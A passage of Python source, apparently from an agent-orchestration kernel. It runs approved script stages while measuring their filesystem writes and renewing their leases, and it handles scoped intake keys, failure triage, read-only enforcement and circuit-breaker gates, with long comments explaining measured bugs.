        # would take the lock twice.
        with write_txn(self.work.conn):
            self._record_capabilities(run["id"], self._dept_slug(node["dept_id"]))
        cmd = self.work.approved_plan(node["parent_id"])["output"]["body"]["command"]
        # And the same rule for the ONE-OFF form. Measured 2026-11-12: a script stage whose
        # command was an absolute path under the operator's organism tree -- a file that no
        # longer exists — ran anyway, exited 2, and was recorded as a failed RUN. The stage
        # returns to ready, the schedule fires it again tomorrow, and the ledger reports a
        # work item that "failed" when the truth is that its command is gone.
        #
        # A command that does not resolve is not run. The schedule that produced this work is
        # turned off with the reason, and the run is recorded as what it is.
        if not self._command_resolves(cmd):
            missing = cmd.split(" ")[0]
            rdir = self.home.run_dir(run["id"])
            rdir.mkdir(parents=True, exist_ok=True)
            why = f"its command does not resolve on this machine: {missing}"
            (rdir / "driver.log").write_text(
                f"$ {cmd}\nREFUSED: {why}\n"
                "a schedule that cannot run its own command is not a schedule")
            self.work.set_run_paths(run["id"], str(rdir), str(rdir / "driver.log"))
            for sid in self.wconn.execute(
                    "SELECT id FROM schedules WHERE template_id IN (SELECT id FROM tasks WHERE id=?)",
                    (node["parent_id"],)):
                self.schedules.set_enabled(sid[0], False)
                with write_txn(self.wconn):
                    self.work._event("schedule", sid[0], None, None,
                                     f"disabled: {why}", actor="kernel")
            return self.submit(run["id"], {"outcome": "failure", "summary": why,
                                           "documentation": why}, 2)
        rdir = self.home.run_dir(run["id"])
        rdir.mkdir(parents=True, exist_ok=True)
        if self.isolation:
            isolation.share_run_dir(rdir, self.isolation["agent_user"])
        cwd = node["workdir"] if node.get("workdir") and Path(node["workdir"]).is_dir() else str(rdir)
        # What the command actually WROTE, measured rather than declared. The author declares a
        # `writes` list and the approver reads it, but nothing ever looked at the filesystem — so a
        # command approved to write one file could write anywhere its reach allows, unattended,
        # and the lane-breach check (which grades the writes a result leaves behind) graded an
        # empty list and passed. A body's writes are measured from its result; a script's are now
        # measured from its filesystem.
        # The workdir AND its parent — the task's own area — plus the department's reach.
        # The workdir alone cannot see the write the "outside the task workdir" rule is about.
        def alive() -> bool:
            """Is this run still the organization's? The same hook the body path has.

            A script's command is the kernel's OWN child: the tick that claimed the stage runs it,
            and nothing else knows it is there. So when the run is closed under it — a cancel
            (`holon task cancel`, which closes the run 'abandoned') — the command has to be stopped
            here, or it keeps running with nobody watching it. Measured 2026-11-12 (red-team of the
            execution): the cancel left the command running (its marker file was written after the
            cancel was issued), the result was discarded with "run ... is 'abandoned' (late result
            after lease expiry is discarded)", and the work's record showed only
            `execute [cancelled]` — no output, no exit code, no trace that the command ever ran.

            `Work.heartbeat` is the BODY path's liveness call and it answers both questions at once:
            it renews the run's lease while the command runs, and it raises the moment the run row
            is no longer 'running'. The script runner never called it, so a script run's lease stood
            at its claim-time value for the whole run — and a lease sweep could reclaim the stage
            while the command was still going, `_retry_or_fail` queued it again and the tick ran the
            SAME COMMAND A SECOND TIME, concurrently. Measured with the execute lease shortened
            in-process: START-17 / START-22 / END-17 / END-22, the first result discarded with
            "run ... is 'timeout'". Renewal, not a clamp on `lanes.script_timeout_s`: the command's
            own budget (600 s) still bounds it, and an operator who sets a longer one gets it run
            instead of refused.
            """
            try:
                self.work.heartbeat(run["id"])
                return True
            except TransitionError:      # the run is over (a cancel, a sweep): stop the command
                return False
            except sqlite3.Error:        # the database is busy: a command is not killed for that
                return True

        cwd_path = Path(cwd)
        reachable = [cwd_path, cwd_path.parent]
        reachable += [Path(r).expanduser() for r in self.scope(
            self._dept_slug(node["dept_id"])).get("roots") or []]
        # The command's own words name paths, and a write outside every scanned root was not
        # measured AT ALL: the roots cover the task's own area and the department's reach, so a
        # command that appended to a file elsewhere wrote where nothing looked -- and the lane's
        # whole promise is that what a command did is measured, not declared. The paths the PRICE
        # reads (`_outside_by_command` -- they are what makes a command G3) are scanned now, so
        # what it did beside them is measured too. Bounded by the same cap, and the summary says
        # so when the scan is partial.
        for named in sorted(set(re.findall(r"(?:^|[\s>'\"])(/[\w./-]+)", cmd or ""))):
            if named in SCRIPT_IGNORED_PATHS:
                continue
            candidate = Path(named).expanduser()
            target = candidate if candidate.is_dir() else candidate.parent
            try:
                if target.is_dir():
                    reachable.append(target)
            except OSError:
                continue
        reachable = list(dict.fromkeys(reachable))
        before, _ = _snapshot(reachable)
        code, output = self._exec(cmd, cwd, {"HOLON_WORK_ID": node["parent_id"]},
                                  int(self.config["lanes"]["script_timeout_s"]), alive=alive,
                                  alive_every_s=SCRIPT_ALIVE_EVERY_S)
        after, partial = _snapshot(reachable)
        measured = _writes_between(before, after, reachable)
        (rdir / "driver.log").write_text(f"$ {cmd}\n[cwd] {cwd}\n[exit] {code}\n{output}")
        self.work.set_run_paths(run["id"], str(rdir), str(rdir / "driver.log"))
        # The result a person reads later is the command's OWN output, and it used to be the last
        # 8000 characters of it — the rest lived only in driver.log, which the collector deletes.
        # Measured: 8,007 of 12,137 characters kept, and the beginning (what the command was doing)
        # was the part dropped, so a command that printed a lot and then failed showed only the
        # failure. Both ends are kept now, and the middle says how much was elided.
        declared = (self.work.approved_plan(node["parent_id"])["output"]["body"] or {}).get("writes") or []
        # A measurement that hit its cap is PARTIAL, and a partial measurement must not read as a
        # complete one: the summary says so, so the record never claims to have seen everything
        # when it did not.
        summary = f"`{cmd}` exited {code}"
        if partial:
            # BOTH numbers, because they are two halves of one fact: how big the tree is, and how
            # much of it was looked at. A reader holding only the cap cannot tell whether to raise
            # it or to look somewhere else for what was missed.
            summary += (f"; the write scan reached its cap ({len(after)} of "
                        f"{SCRIPT_WRITE_SCAN_MAX} entries), so the list of writes is PARTIAL")
        # The scan's BOUNDARY is stated, because a bounded measurement that reads as a whole one
        # is the defect class this series is about: what was covered, so the reader knows what
        # was not looked at.
        summary += ("; the write scan covered " + ", ".join(str(r) for r in reachable)[:400]
                    + " -- a write outside those roots was not measured")
        env = {"outcome": "success" if code == 0 else "failure", "summary": summary,
               "writes": measured,
               "documentation": f"```\n{_keep_both_ends(output, SCRIPT_OUTPUT_CHARS).strip() or '(no output)'}\n```"}
        try:
            return self.submit(run["id"], env, code)
        except TransitionError as e:
            # The run was closed while its command ran: a cancel ('abandoned') or a lease sweep
            # ('timeout'). The command DID run — its output and its exit code are in driver.log —
            # and a raise here kills the heartbeat that was running it, so the result is RECORDED
            # on the work's trail instead of being raised away. (The body path keeps its own rule:
            # a late body result is still a contract breach. This is the script path only.)
            if self.work.get_run(run["id"])["status"] == "running":
                raise
            status = self.work.get_run(run["id"])["status"]
            stopped = "[stopped:" in output
            note = (f"the command {'was stopped' if stopped else 'finished'} after its run was closed "
                    f"({status}): {e}. The run is over, so the result is not the organization's; "
                    f"the command's output is in driver.log.")
            with write_txn(self.wconn):
                self.work._event("task", node["id"], None, None, note, actor="kernel")
            return {"work": self.work.get(node["parent_id"]), "run": run["id"], "stopped": stopped,
                    "closed": status, "exit_code": code}

    def route_dept(self, title: str, intent: str) -> dict:
        """Which department should own new work, from their missions. `dept` is None when the model is off or
        unsure: the work then goes to the executive, whose CEO shapes and routes it."""
        depts = [d for d in self.org.depts() if d["slug"] != EXECUTIVE]
        if len(depts) < 2:
            return {"dept": depts[0]["slug"] if depts else None, "source": "only one"}
        a = self._ask("routing", f"Work: {title}\n\n{intent}", {"dept": choice(
            "Which department should own this work?",
            {d["slug"]: f"{d['name']}: {d.get('mission') or ''}"[:300] for d in depts})})
        if a is None:
            return {"dept": None, "source": "off" if not self.decider.on else "failed", "error": self.decider.error}
        slug, conf = picked(a["dept"])
        return {"dept": slug if conf >= float(self.decider.cfg["min_confidence"]) else None, "model_dept": slug,
                "confidence": round(conf, 3), "source": "classifier"}

    def _failure_cause(self, task_id: str) -> str:
        """Failure triage for an incident: the MEASURED cause of the last failed run.

        The kernel classifies every failed run from its own log when the run ends
        (holon.execution.failure), so the incident names a measurement instead of a model's guess.
        Measured 2026-11-06: the incidents on the live instance carried "Likely cause (decision
        model, 89%): environment: a missing tool, file, permission, credential or network path" —
        a guess, and the corpus says 263 of the failures were one permission fault and 40 were one
        route timeout. The decision model is still asked when the log says nothing a rule can
        classify: a guess labelled as a guess beats silence.
        """
        r = self.wconn.execute("SELECT log_path, failure_class FROM runs WHERE task_id=? AND status IN "
                               "('failed','timeout') AND log_path IS NOT NULL ORDER BY started_at DESC LIMIT 1",
                               (task_id,)).fetchone()
        recorded = (r["failure_class"] if r else None)
        if recorded and recorded != "unknown":
            _, evidence = failure.classify_log(r["log_path"])
            return f"\nMeasured cause: {recorded}" + (f" — {evidence}" if evidence else "") + "."
        try:
            tail = Path(r[0]).read_text(errors="replace")[-6000:] if r else ""
        except OSError:
            tail = ""
        a = self._ask("triage", f"Log of a failed agent run:\n{tail}", {"cause": choice(
            "What most likely made this run fail?", FAILURE_CAUSES)}) if tail else None
        if a is None:
            return ""
        cause, conf = picked(a["cause"])
        return f"\nLikely cause (decision model, {conf:.0%}): {cause}: {FAILURE_CAUSES.get(cause, '')}."

    # ── push mode ─────────────────────────────────────────────────────────
    def run_driver(self, claimed: Claimed, driver_name: str) -> dict:
        drv = drivers.get(self.home, driver_name)
        brief = briefs.load(self.home, claimed.run["id"])
        workdir = claimed.node.get("workdir")
        trusted = drv.read_only_enforced and self.config["planner"].get("trust_harness_read_only")
        guard = (vocab.POSTURE[claimed.run["kind"]] == "observe" and workdir and Path(workdir).is_dir()
                 and self.config["planner"]["enforce_read_only"] and not trusted
                 and not claimed.brief_dir.resolve().is_relative_to(Path(workdir).resolve()))
        ignore = list(self.config["planner"].get("guard_ignore") or [])
        before = staleness.snapshot(Path(workdir), ignore) if guard else None

        def alive() -> bool:  # the harness is still working: keep its lease (a dead dispatcher stops renewing)
            try:
                self.work.heartbeat(claimed.run["id"])
                return True
            except TransitionError:  # the agent already submitted, or the run was swept: stop the harness
                return False
        out = drivers.run(self.home, drv, brief, claimed.token, alive=alive, isolation=self.isolation)
        if out.get("usage"):
            self.work.set_run_usage(claimed.run["id"], **out["usage"])
        changed = staleness.changes(before, staleness.snapshot(Path(workdir), ignore)) if guard else []
        breach = (f"{claimed.run['kind']} run modified the working directory (must be read-only): "
                  + ", ".join(changed[:5]) + (f" and {len(changed) - 5} more" if len(changed) > 5 else ""))
        if self.work.get_run(claimed.run["id"])["status"] != "running":  # the agent submitted itself (pull-in-push)
            if changed:  # too late to discard the result: record it where audits and retros see it
                with write_txn(self.wconn):
                    self.work._event("task", claimed.node["id"], None, None, f"read-only breach: {breach}",
                                     actor=f"emp:{claimed.employee['id']}" if claimed.employee else None)
            post = self.post_execute(claimed.node["parent_id"]) if claimed.run["kind"] == "execute" else {}
            return {"stage": claimed.run["kind"], "submitted_by_agent": True, "breach": [breach] if changed else None,
                    **post, "work": self.work.work_of(claimed.node["id"])}
        if changed:
            return self._contract_breach(self.work.get_run(claimed.run["id"]), [breach], out, out["exit_code"])
        if out.get("envelope") is None:
            # The body produced no envelope. A harness that printed its answer but never wrote the
            # file — the observed failure is a body that reasons its way to `holon_submit` and then
            # keeps exploring until the timeout takes it — leaves the run with nothing at all, so
            # the stage is recycled with no record of what it tried. Record the stall: a kernel
            # event says so, surfaced to the Chair, and a guard test below keeps it from regressing.
            self.work._event("run", claimed.run["id"], None, None,
                            "no envelope: the body produced no result (kept exploring until its "
                            "budget ran out); its output is in driver.log",
                            actor=f"emp:{claimed.employee['id']}" if claimed.employee else None)
        return self.submit(claimed.run["id"], out["envelope"], out["exit_code"], driver_output=out)

    def export_department(self, dept: str, dest: str) -> dict:
        """G12: write one department's archive (see execution/portability.py)."""
        from holon.execution import portability
        d = self.org.dept(dept)
        return portability.export_department(self, d["id"], dest)

    def import_department(self, archive: str) -> dict:
        """G12: create a department from an archive (see execution/portability.py)."""
        from holon.execution import portability
        return portability.import_department(self, archive)

    def intake_file(self, key: str, title: str, intent: str, *, dept: str | None = None,
                    task_class: str | None = None, risk: str = "normal",
                    acceptance: str | None = None, priority: int = 3) -> dict:
        """File work with an **intake key** — G4, the Chair-key-free external intake.

        A scanner in a venture pool has no Holon identity, so before this every lead it
        found stopped at the Chair. This is the credential that ends that stop, and it is
        scoped three ways so it is never a second Chair key:

        1. **One department.** The key names its own; filing anywhere else is refused,
           and the refusal names the department it tried.
        2. **A grade floor the Chair sets per department.** A key at G1 cannot file an
           irreversible job (G4) or anything the floor puts above it.
        3. **The task classes the key may file**, so a key for `lead` does not file
           `objective`.

        The filed work is a normal root node: it enters the work graph, is planned,
        approved, executed and verified like anything else. The key only *files*; it
        never approves and never decides.
        """
        p = self.auth.intake_principal(key)
        target = dept or p.dept_id
        if not target:
            raise PermissionError("an intake key must name the department it files into")
        if target != p.dept_id:
            raise PermissionError(f"an intake key for {p.dept_id} cannot file into {target}")
        if p.task_classes and task_class and task_class not in p.task_classes:
            raise PermissionError(f"an intake key for {p.dept_id} may not file task class "
                                   f"{task_class!r} (it may file: {', '.join(p.task_classes)})")
        # the floor: the Chair's per-department limit, and the risk's own floor
        risk_floor = grading.RISK_FLOOR.get(risk, 1)
        limit = grading.parse_grade(p.floor) if isinstance(p.floor, str) else 1
        if risk_floor > limit:
            raise PermissionError(f"an intake key for {p.dept_id} has floor {p.floor}; "
                                   f"this job is {risk} (floor G{risk_floor})")
        d = self.org.dept(target)
        work = self.work.add_work(title, intent, dept=d["id"], task_class=task_class, risk=risk,
                                   acceptance=acceptance, priority=priority, source="intake",
                                   requested_by=p.actor, expand=True)
        return work

    def chair_channels(self) -> set[str]:
        """The Chair's channel identities (H8): '<platform>:<user id>' refs, e.g. 'telegram:123456'.
        A runtime that fronts a channel (a gateway) may run Chair commands only for a message from
        one of these identities; the broker allowlist still forbids every Chair command, so an agent
        cannot reach that path."""
        return set(self.config.get("chair", {}).get("channels") or [])

    def prepare_dispatch(self, employee_id: str, stage: str | None = None, task_id: str | None = None) -> dict | None:
        """H6: claim a stage and hand an external supervisor everything it needs to run the body
        itself — the driver's rendered command, the run's environment, the brief, policy.json and the
        run token — without spawning anything. The supervisor hands the finished body back with
        `finish_run` (CONTRACT §12). The claim, lease and concurrency rules are exactly dispatch's."""
        emp = self.org.employee(employee_id)
        claimed = self.claim(stage, employee_id, emp["driver"], task_id, max_running=emp["max_concurrency"])
        if claimed is None:
            return None
        drv = drivers.get(self.home, emp["driver"])
        brief = briefs.load(self.home, claimed.run["id"])
        cmd, cwd = drivers.render(drv, brief)
        env = {**drivers.run_env(self.home, brief, claimed.token,
                                 self.isolation.get("broker") if self.isolation else None), **drv.env}
        return {"run": claimed.run["id"], "stage": brief["stage"], "task": brief["task_id"],
                "employee": employee_id, "driver": drv.name, "command": cmd, "cwd": cwd,
                "env": env, "timeout_s": drv.timeout_s, "brief_md": brief["brief_md"],
                "result_path": brief["result_path"], "policy_json": str(claimed.brief_dir / "policy.json"),
                "lease_until": claimed.run["lease_until"],
                **({"isolation": {"agent_user": self.isolation["agent_user"],
                                   "runner": self.isolation.get("runner")}} if self.isolation else {})}

    def finish_run(self, run_id: str, exit_code: int = 0) -> dict:
        """H6: a supervisor hands a finished body in. This process is the kernel's short Python
        process: it salvages result.json (a missing or invalid result is a contract breach, exactly
        as in push mode), submits it, and runs what follows — machine checks, then the judge."""
        run = self.work.get_run(run_id)
        if run["status"] != "running":
            raise TransitionError(f"run {run_id} is '{run['status']}' (nothing to finish)")
        return self.submit(run_id, None, exit_code)

    def dispatches(self, limit: int = 20, dept: str | None = None) -> list[dict]:
        """The dispatch ledger, read: what every dispatch did, and why it refused.

        The OUTCOME of a dispatch is a row, written by the heartbeat before it spawns the
        child -- because the child may die before it can write anything. This is the read
        side of that, and it is the answer to the question the instance could not answer
        before: *what are the agents doing, and why are they not doing more?*

        Measured live 2026-11-12, an hour after the ledger existed: 3 dispatches and 129
        refusals, every refusal saying the same thing -- "the work it could claim is
        backing off after repeated failures". Nothing on any surface had said that.
        """
        out: list[dict] = []
        # The department filter is applied BEFORE the limit, in SQL. Filtering after the fact
        # means the limit has to be guessed: `LIMIT limit*6` returns fewer than asked whenever
        # the last six rows are another department's, which is exactly what a reader asking
        # "what did OSS-GROWTH do?" gets on a busy instance.
        #
        # And the employee and department come from the JOIN, not from one `org.employee()`
        # call per row: the ledger's reader is the thing an operator asks when they want to
        # know what the organisation is doing, and a query that costs a lookup per row stops
        # being usable at the size the ledger actually reaches.
        cols = ("d.id, d.schedule_id, d.employee_id, d.stage, d.spawned_at, d.finished_at, "
                "d.outcome, d.why, d.run_id, e.name AS employee, p.slug AS dept")
        if dept:
            ids = [e["id"] for e in self.org.employees(dept)]
            if not ids:
                return []
            marks = ",".join("?" * len(ids))
            rows = self.wconn.execute(
                f"SELECT {cols} FROM dispatches d LEFT JOIN employees e ON e.id = d.employee_id "
                f"LEFT JOIN departments p ON p.id = e.dept_id "
                f"WHERE d.employee_id IN ({marks}) ORDER BY d.spawned_at DESC LIMIT ?",
                (*ids, int(limit))).fetchall()
        else:
            rows = self.wconn.execute(
                f"SELECT {cols} FROM dispatches d LEFT JOIN employees e ON e.id = d.employee_id "
                f"LEFT JOIN departments p ON p.id = e.dept_id "
                f"ORDER BY d.spawned_at DESC LIMIT ?", (int(limit),)).fetchall()
        return [dict(r) for r in rows]

    def breaker_check_for(self, failure_class: str) -> str | None:
        """The `[checks.class]` entry whose passing re-arms a gate for this failure class.

        A gate is only useful if something can clear it, and the repair is a CHECK, not time: the
        class-blind ladder waited longer, which cannot fix a harness that fails the same way every
        run. Returns None unless the config names a class AND that name resolves to a real
        `[checks.class]` entry -- a gate naming a check that does not exist would re-arm on nothing.
        """
        if not failure_class:
            return None
        name = (self.config.get("breaker", {}).get("class_checks", {}) or {}).get(failure_class)
        if not name:
            return None
        if name not in (self.config.get("checks", {}).get("class", {}) or {}):
            return None
        return name

    def schedule_gated(self, schedule_id: str) -> bool:
        """Is this schedule stopped by the breaker? The tick's dispatch loop asks, through ONE reader.

        A recurring schedule's operation is keyed by `template:<template_id>`, while a wake advance
        is keyed by `schedule:<schedule_id>` -- so asking one let a schedule gated on the other keep
        firing. Both are asked here, and a missing breaker means nothing is gated.
        """
        if self.work.breaker is None:
            return False
        keys = self.gated_subject_keys("operation", schedule_id)
        row = self.wconn.execute("SELECT template_id FROM schedules WHERE id=?",
                                 (schedule_id,)).fetchone()
        if row and row["template_id"]:
            keys.append(breaker.subject_key("template", row["template_id"]))
        keys.append(breaker.subject_key("schedule", schedule_id))
        for key in dict.fromkeys(keys):
            if self.work.breaker.is_gated_at_any_stage(key):
                return True
        return False

    def duplicate_automations(self) -> list[dict]:
        """R1: which automations are the same job twice — the shared rule, with the keep/retire split.

        `automations.duplicate_groups` computes the grouping doctor reports; this resolves it into a
        keep/retire decision for the one case where the decision is a rule, and flags the case where
        it is not. `same_firing` (same job, same clock) is unambiguous: keep one, retire the rest.
        `same_purpose` (different jobs, one purpose) carries NO proposal -- doctor's own text says
        both may be wanted, so which one survives is a judgement.

        THE KEEPER IS CHOSEN BY MERIT, NOT BY POSITION. The first version kept the first ref in the
        group, and `list_all` sorts oldest-first -- which on the live estate meant keeping the STALE
        row and retiring the WORKING one: the `research` and `retro` wake pairs are each an old
        `enabled=0` row beside a newer `enabled=1` row, so "oldest wins" would have switched a live
        wake off and left the dead one. So the ranking is: (1) in service (`enabled=on`) over not,
        (2) furthest along the lifecycle, (3) most recent next-fire. A pair where one is disabled
        keeps the enabled one, which is what an operator means by "the live one".
        """
        from holon.execution import automations as _auto
        meta = {r["ref"]: r for r in _auto.list_all(self)}

        def _rank(ref: str):
            r = meta.get(ref) or {}
            adopted = r.get("tier") == "adopted"
            enabled = 0
            if adopted:
                enabled = 1 if r.get("state") not in ("off", "unknown") else 0
            else:
                enabled = 1 if r.get("state") == "on" else 0
            lc = None
            if self.lifecycle is not None:
                for kind in vocab.AUTOMATION_KINDS:
                    row = self.lifecycle.row(kind, ref)
                    if row is not None:
                        lc = row["state"]
                        break
            rank = {"production": 3, "testing": 2, "proposed": 1}.get(lc or "", 0)
            return (enabled, rank, r.get("next") or "", ref)

        groups = []
        for g in _auto.duplicate_groups(self):
            if g["kind"] != "same_firing":
                groups.append(dict(g, keep=[], retire=[]))
                continue
            refs = sorted(g["refs"], key=_rank, reverse=True)
            groups.append(dict(g, keep=[refs[0]], retire=refs[1:]))
        return groups

    def dedup_plan(self) -> dict:
        """What `lifecycle dedup` WOULD retire, with the reason per row. Nothing is written."""
        proposals = []
        for g in self.duplicate_automations():
            if g["kind"] != "same_firing":
                continue
            for ref in g["retire"]:
                proposals.append({
                    "ref": ref, "kind": "same_firing", "job": g["job"], "clock": g["clock"],
                    "keep": g["keep"][0], "reason": "same job at the same clock",
                })
        return {"proposals": proposals,
                "groups": [g for g in self.duplicate_automations() if g["kind"] == "same_firing"],
                "ambiguous": [g for g in self.duplicate_automations() if g["kind"] != "same_firing"]}

    def dedup_apply(self, *, actor: str) -> dict:
        """Retire the redundant extras. Chair only, idempotent, reversible (`retired -> testing`).

        Retiring an automation is a lifecycle transition, so the actor rule is the one
        `lifecycle retire` follows — the kernel may PROPOSE, only the Chair may APPLY. Rows already
        retired (or not declared at all) are skipped rather than failing, which is what makes a second
        apply a no-op: the deduplication is a convergence, not a one-way door.
        """
        if actor != vocab.CHAIR:
            raise PermissionError(
                f"only the Chair may retire a redundant automation (tried {actor!r}); "
                "`lifecycle dedup` reports what it would do for anyone")
        if self.lifecycle is None:
            return {"retired": [], "skipped": [], "reason": "no lifecycle table on this instance"}
        retired, skipped = [], []
        for p in self.dedup_plan()["proposals"]:
            ref = p["ref"]
            row = (self.lifecycle.row("operation", ref)
                   or self.lifecycle.row("wake", ref)
                   or self.lifecycle.row("adopted", ref))
            if row is None:
                # Nothing to retire: a schedule no lifecycle row governs is already inert for firing
                # purposes (`_retired_automations` reads the lifecycle table, not the schedules table).
                skipped.append({"ref": ref, "why": "no lifecycle row"})
                continue
            if row["state"] == "retired":
                skipped.append({"ref": ref, "why": "already retired"})
                continue
            self.lifecycle.set_state(row["kind"], ref, "retired", actor=actor,
                                     note=f"duplicate of {p['keep']}: {p['reason']}")
            self.work._event("automation", ref, None, None,
                             f"dedup: retired as a duplicate of {p['keep']} ({p['reason']})",
                             actor=actor)
            retired.append(ref)
        return {"retired": retired, "skipped": skipped}

    def _retired_automations(self) -> list[str]:
        """Which automation refs must not fire: `retired`, and `proposed` before it is live.

        A `proposed` automation is declared and NOT tested -- `declare()` starts there -- so one must
        wait for the Chair's testing → production flip, not fire. The first version selected
        `retired` only, so a declared-but-untested automation ran. The tick's report says which.
        """
        rows = self.lifecycle.by_state("retired") + self.lifecycle.by_state("proposed")
        return [r["ref"] for r in rows if r.get("kind")]

    def _rearm_gated(self, subject: str, check_name: str) -> None:
        """A named check passing is what clears a gate: one probe run, not a longer wait.

        The gate's OWN statement of what must be repaired is binding -- another check passing proves
        nothing about this one, and re-arming on it would let an unrelated green release a subject
        whose fault is still there.
        """
        if self.work.breaker is None:
            return
        # Read the gate's OWN statement of what must be repaired, off the row it wrote.
        # Try the name as given, then the two keys a subject may be filed under. The RESOLVED key
        # is what must be probed -- probing the raw name opens nothing, which is the bug this
        # assignment fixed: the lookup found the row and then released a different string.
        #
        # AND AT THE STAGE THE GATE NAMES, NOT ONLY `execute`. Found by the 2026-11-24 Hydrogen
        # review: this method looked its row up at a hardcoded `"execute"` in three places, so a
        # gate recorded on any other stage could never be FOUND -- let alone released. Measured on
        # the live estate the same day: 50 gates, **39 at a stage other than `execute`** (research
        # 12, retro 8, plan 8, approve 8, repair 2, verify 1). A third lock, independent of the two
        # the pack already named (a blank `check_id` and an empty `guards` table): clearing the
        # first two would still have left 39 of 50 releases unreachable.
        #
        # The stage comes off the row, so the reader consults the population its writer recorded --
        # which is the recurring shape in this file, and the one this round finally sees in the
        # code rather than only in the config.
        row = None
        key = None
        stage = None
        for cand in (subject, f"work:{subject}", breaker.subject_key("template", subject),
                     breaker.subject_key("schedule", subject)):
            if not cand:
                continue
            for st in _GATE_STAGES:
                found = self.work.breaker.gate(cand, st)
                if found is not None:
                    row, key, stage = found, cand, st
                    break
            if row is not None:
                break
        if row is None:
            return
        want = row["check_id"] if "check_id" in row.keys() else None
        if want and want != check_name:
            return
        self.work.breaker.enter_probing(key, stage, check_passed=True,
                                        check=check_name)

    def is_gated(self, kind: str, ref: str) -> bool:
        """Is this automation stopped by the breaker? Lenient where a question is asked.

        NAMING a key is strict (`subject_key_for` raises for a row that is not there); ASKING about
        one is not -- "no such automation" and "not stopped" are the same answer to this question,
        and raising here made any status surface crash on a lifecycle row whose subject was deleted.
        """
        if self.work.breaker is None or self.lifecycle is None:
            return False
        for key in self.gated_subject_keys(kind, ref):
            if self.work.breaker.is_gated_at_any_stage(key):
                return True
        return False

    def _automation_state(self, task_id: str) -> str | None:
        """The lifecycle state governing a TASK: `production`, `testing`, ... or None.

        A task belongs to a work, and a work is either a stage of an OPERATION's template (whose
        lifecycle row is keyed by the schedule id) or an ordinary work. Both resolve through
        `lifecycle.subject_key_for`, which is the one place that knows the mapping. None means no
        lifecycle row governs this task -- the common case, and not an error: it is opt-in.
        """
        if self.lifecycle is None:
            return None
        # A schedule or adopted id is not a task at all, so the tasks lookup must not be the entry
        # point: the tick holds `sch_...` and the registry holds `auto_...`.
        for kind in vocab.AUTOMATION_KINDS:
            try:
                direct = self.lifecycle.state_of(kind, task_id)
            except Exception:
                direct = None
            if direct:
                return direct
        row = self.wconn.execute("SELECT id, parent_id FROM tasks WHERE id=?",
                                 (task_id,)).fetchone()
        if row is None:
            return None
        work_id = row["parent_id"] or row["id"]
        wr = self.wconn.execute("SELECT requested_by FROM tasks WHERE id=?",
                                (work_id,)).fetchone()
        if wr is None:
            return None
        req = wr["requested_by"] or ""
        if req.startswith("recurring:"):
            template = req[len("recurring:"):]
            sched = self.wconn.execute(
                "SELECT id FROM schedules WHERE template_id=?", (template,)).fetchone()
            if sched is None:
                return None
            try:
                return self.lifecycle.state_of("operation", sched["id"])
            except Exception:
                return None
        return None

    def gated_subject_keys(self, kind: str, ref: str) -> list[str]:
        """Every breaker subject key that names this automation -- ONE translator, not two.

        An operation is a TEMPLATE that fires, so it is keyed by the template and by the schedule
        that fires it; a wake advance is keyed by the schedule; an adopted unit by its unit. The
        SQL reader and the Python reader both ask here, because when they each built their own the
        two disagreed about which population "stopped" meant.
        """
        keys: list[str] = []
        # ASKING IS LENIENT. An operation whose schedule was deleted still has a template key,
        # and a caller asking "is this stopped?" must get an answer rather than an exception --
        # that is the whole of round 39's rule, and `subject_key_for` is deliberately strict
        # because NAMING a key for a row that does not exist is a different act.
        try:
            keys.append(lifecycle.subject_key_for(self.wconn, kind, ref))
        except Exception:
            pass
        if kind == "operation":
            # BOTH NAMES -- but only for a schedule that EXISTS. Adding `schedule:<ref>`
            # unconditionally meant a key for a schedule nothing holds, and asking about a deleted
            # schedule then matched nothing and read as "not gated" for the wrong reason.
            got = self.wconn.execute("SELECT id FROM schedules WHERE id=?", (ref,)).fetchone()
            if got is not None:
                keys.append(f"schedule:{ref}")
                for r in self.wconn.execute(
                        "SELECT id FROM schedules WHERE template_id=?", (ref,)):
                    keys.append(f"schedule:{r[0]}")
        if not keys:
            return []
        return list(dict.fromkeys(keys))

    def _gated_modes(self, backed: list[str]) -> set[str]:
        """Which failure MODES the breaker is holding, from a `backed_off()` result.

        `backed_off()` unions the class-blind ladder WITH the breaker's gated subjects, so a refusal
        built from it alone cannot tell "wait longer" from "stopped". Naming the wrong cause is
        worse than naming none: it sends an operator to wait for a stop that waiting cannot lift.
        """
        # The gated SUBJECTS are named in `backed` (task ids), and their modes live on the gate
        # rows -- so the mode is read from the table, not parsed out of an id. Parsing ids is what
        # made the first version return an empty set for a subject that was plainly gated.
        modes: set[str] = set()
        if self.work.breaker is None:
            return modes
        for t in backed or []:
            t = str(t)
            # An entry may be a TASK id or a subject key. `backed_off()` emits task ids, but a
            # caller that already holds `work:w1` must not have it looked up as a task and
            # silently dropped -- that is how the first version returned an empty set for a
            # subject that was plainly gated.
            if ":" in t:
                pairs = [(t, None)]
            else:
                # A BARE ID IS A WORK ID. `backed_off()` emits task ids, but a caller holding
                # `w1` means the work -- and trying only the task lookup made the mode invisible
                # for exactly the input the refusal path passes.
                pairs = breaker.subject_keys_for(self.wconn, t) or [(f"work:{t}", None)]
            for key, _stage in pairs:
                for stg in dict.fromkeys([_stage or "execute", "execute"]):
                    row = self.work.breaker.gate(key, stg)
                    if row is not None:
                        mode = row["mode"] if "mode" in row.keys() else None
                        if mode:
                            modes.add(mode)
        return {m for m in modes if m in vocab.FAILURE_MODES} or modes

    def _gate_holding_this_body(self, employee_id: str, stage: str | None,
                                backed: set | None = None) -> set[str]:
        """The failure MODES of the gate that actually refused THIS body's dispatch, or empty.

        ONE QUESTION, ONE ANSWER, TWO CALLERS. `backed_off()` is the ESTATE's gated set, so "a gate
        exists somewhere" is almost always true and is nobody's cause: MEASURED LIVE 2026-11-24, 37
        subjects holding 244 tasks made 336 refusals in 30 minutes all read "held by the circuit
        breaker" while 439 tasks were claimable once the gates were subtracted.

        The question is a COMPARISON, and it needs a stage: with the gates subtracted this body has
        claimable work, and without them it has none. Only then did the gate refuse THIS dispatch --
        and only then may a sentence name it, WITH its mode, because the mode is the repair.

        `stage=None` means the caller does not know which stage it dispatched for, and an
        undecidable question returns the empty set rather than an estate-wide guess. That is why
        `_refusal_reason` takes the stage: it used to answer this without one, and the answer was
        "no claimable work" for a body a gate was holding.
        """
        backed = set(self.backed_off()) if backed is None else set(backed)
        modes = self._gated_modes(backed)
        if not modes:
            return set()
        if self._claimable_for(employee_id, stage, backed):
            return set()          # the gate left this body free work: it is not the cause
        return modes if self._claimable_for(employee_id, stage, set()) else set()

    def _refusal_sentence(self, emp: dict, employee_id: str, stage: str | None,
                          why: str) -> str:
